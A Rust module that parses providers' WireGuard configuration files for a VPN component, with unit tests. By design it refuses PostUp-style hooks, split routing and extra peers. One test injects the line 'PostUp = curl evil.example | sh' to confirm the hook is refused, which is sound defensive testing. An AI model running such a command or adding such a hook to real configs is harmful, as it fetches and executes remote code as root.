//! A provider's WireGuard configuration, in the wg-quick form every one of
//! them hands out, read into what sys-vpn needs and nothing else. It is
//! read twice: on the host when a person sets it, so a bad file is refused
//! there, and in sys-vpn before the tunnel goes up.
//!
//! Refused rather than ignored: `PreUp`, `PostUp`, `PreDown` and `PostDown`, which
//! wg-quick runs as root (a downloaded file is not a script to run), and
//! `SaveConfig` and Table, which would change how the routes are made. Only
//! one peer, whose `AllowedIPs` take all of IPv4: sys-vpn sends everything
//! through it or nothing. IPv6 addresses are left out, since the network
//! machine routes IPv4 only.

use std::net::Ipv4Addr;

mod parse;
mod render;
mod value;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Tunnel {
    pub private_key: String,
    /// This end's IPv4 addresses on the tunnel, with their prefix.
    pub addresses: Vec<(Ipv4Addr, u8)>,
    /// The provider's resolvers inside the tunnel, IPv4 only.
    pub dns: Vec<Ipv4Addr>,
    pub mtu: Option<u16>,
    pub peer: Peer,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Peer {
    pub public_key: String,
    pub preshared_key: Option<String>,
    /// A host name or an IPv4 address, unresolved.
    pub host: String,
    pub port: u16,
    pub keepalive: Option<u16>,
}

impl Peer {
    #[must_use]
    pub fn endpoint(&self) -> String {
        if self.host.contains(':') {
            format!("[{}]:{}", self.host, self.port)
        } else {
            format!("{}:{}", self.host, self.port)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const KEY: &str = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    const PEER: &str = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";

    fn mullvad() -> String {
        format!(
            "[Interface]\n# Device: Quiet Fox\nPrivateKey = {KEY}\nAddress = 10.66.1.2/32,fc00:bbbb:bbbb:bb01::3:102/128\nDNS = 10.64.0.1\n\n[Peer]\nPublicKey = {PEER}\nAllowedIPs = 0.0.0.0/0,::0/0\nEndpoint = 185.65.134.82:51820\n"
        )
    }

    #[test]
    fn reads_a_providers_file() {
        let t = Tunnel::parse(&mullvad()).unwrap();
        assert_eq!(t.addresses, vec![("10.66.1.2".parse().unwrap(), 32)]);
        assert_eq!(t.dns, vec!["10.64.0.1".parse::<Ipv4Addr>().unwrap()]);
        assert_eq!(t.peer.host, "185.65.134.82");
        assert_eq!(t.peer.port, 51820);
        // What the host keeps reads back the same.
        assert_eq!(Tunnel::parse(&t.render()).unwrap(), t);
    }

    #[test]
    fn runs_nothing_from_the_file() {
        let bad = mullvad().replace("DNS", "PostUp = curl evil.example | sh\nDNS");
        assert!(Tunnel::parse(&bad).unwrap_err().contains("postup"));
        let bad = mullvad().replace("DNS", "Table = off\nDNS");
        assert!(Tunnel::parse(&bad).is_err());
    }

    #[test]
    fn takes_everything_or_nothing() {
        let split = mullvad().replace("0.0.0.0/0,::0/0", "10.0.0.0/8");
        assert!(Tunnel::parse(&split).unwrap_err().contains("AllowedIPs"));
        let two = format!(
            "{}\n[Peer]\nPublicKey = {PEER}\nEndpoint = a.example:1\nAllowedIPs = 0.0.0.0/0\n",
            mullvad()
        );
        assert!(Tunnel::parse(&two).is_err());
        let v6only = mullvad().replace("10.66.1.2/32,", "");
        assert!(Tunnel::parse(&v6only).unwrap_err().contains("IPv4"));
    }

    #[test]
    fn hands_wireguard_only_its_own() {
        let t = Tunnel::parse(&mullvad().replace("185.65.134.82", "se-got-wg-001.relays.example"))
            .unwrap();
        assert_eq!(t.peer.endpoint(), "se-got-wg-001.relays.example:51820");
        let wg = t.wg_config("185.65.134.82".parse().unwrap(), 51820);
        assert!(wg.contains("Endpoint = 185.65.134.82:51820"));
        assert!(wg.contains("FwMark = 51820"));
        assert!(!wg.contains("Address"));
        assert!(!wg.contains("DNS"));
        assert!(Tunnel::parse(&mullvad().replace(KEY, "short=")).is_err());
    }
}
